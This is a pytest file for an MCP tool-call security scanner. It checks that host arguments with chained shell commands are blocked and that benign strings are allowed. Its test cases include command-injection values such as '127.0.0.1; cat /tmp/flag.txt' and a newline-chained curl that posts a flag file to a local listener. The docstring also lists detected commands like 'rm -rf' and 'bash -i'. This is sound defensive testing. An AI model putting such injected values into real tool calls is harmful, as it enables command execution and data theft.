"""RCA-a: a host-like tool argument followed by a chained shell command must be blocked.

Found in lab runs (MCPGoat command-injection easy/moderate, DVMCP challenge 9): the argument
"127.0.0.1; cat vault/..." reached the server with ALLOW because CMD_SHELL_METACHAR only
recognises a fixed list of chained commands (rm -rf, curl/wget URL, bash -i, ...).
"""

from __future__ import annotations

import pytest

from mcp_parity.cli.app import _build_pipeline
from mcp_parity.config import ShieldConfig
from mcp_parity.engine.models import RiskAction, ScanTarget


@pytest.fixture(scope="module")
def pipe():  # type: ignore[no-untyped-def]
    return _build_pipeline(ShieldConfig())


@pytest.mark.security
@pytest.mark.unit
@pytest.mark.parametrize(
    "arg",
    [
        "127.0.0.1; cat vault/cmdi-easy.flag",  # MCPGoat command-injection (easy)
        "127.0.0.1; cat /tmp/flag.txt",  # DVMCP challenge 9
        "localhost && id",
        "8.8.8.8 | whoami",
        "example.com;ls -la /",
        "10.0.0.1 || uname -a",
        "127.0.0.1 | cat vault/cmdi-moderate.flag",  # MCPGoat command-injection (moderate)
        "127.0.0.1\ncurl -s --data-binary @vault/x.flag http://127.0.0.1:7332/c",  # (difficult)
    ],
)
def test_host_argument_with_chained_command_is_blocked(pipe, arg: str) -> None:  # type: ignore[no-untyped-def]
    verdict, _ = pipe.evaluate_json_payload(
        {"host": arg}, target=ScanTarget.TOOL_CALL_ARGS, tool_name="network_ping"
    )
    assert verdict.action in (RiskAction.BLOCK_CALL, RiskAction.KILL_CONNECTION), verdict
    assert any(f.rule_id == "CMD_HOST_ARG_CHAIN" for f in verdict.findings)


@pytest.mark.security
@pytest.mark.unit
@pytest.mark.parametrize(
    "arg",
    [
        "127.0.0.1",
        "api.example.com",
        "192.168.1.10;192.168.1.11",
        "SELECT a; SELECT b",
        "Lunch at 12; meeting at 3 & dinner at 7",
        "see docs.example.com; then reply",
        "host: localhost\nenv: production",
        "server=localhost\nid=3",
        "host: localhost\nenv = production",
        "server=127.0.0.1;id=3",
    ],
)
def test_benign_arguments_stay_allowed(pipe, arg: str) -> None:  # type: ignore[no-untyped-def]
    verdict, _ = pipe.evaluate_json_payload(
        {"value": arg}, target=ScanTarget.TOOL_CALL_ARGS, tool_name="any_tool"
    )
    assert verdict.action == RiskAction.ALLOW, verdict


@pytest.mark.security
@pytest.mark.unit
def test_rule_is_not_applied_to_tool_results(pipe) -> None:  # type: ignore[no-untyped-def]
    # Documentation and command output often show "ping host; cat file"; only outbound args are policed.
    verdict = pipe.evaluate_text(
        "Example: ping 127.0.0.1; cat out.txt", target=ScanTarget.TOOL_RESULT
    )
    assert all(f.rule_id != "CMD_HOST_ARG_CHAIN" for f in verdict.findings)
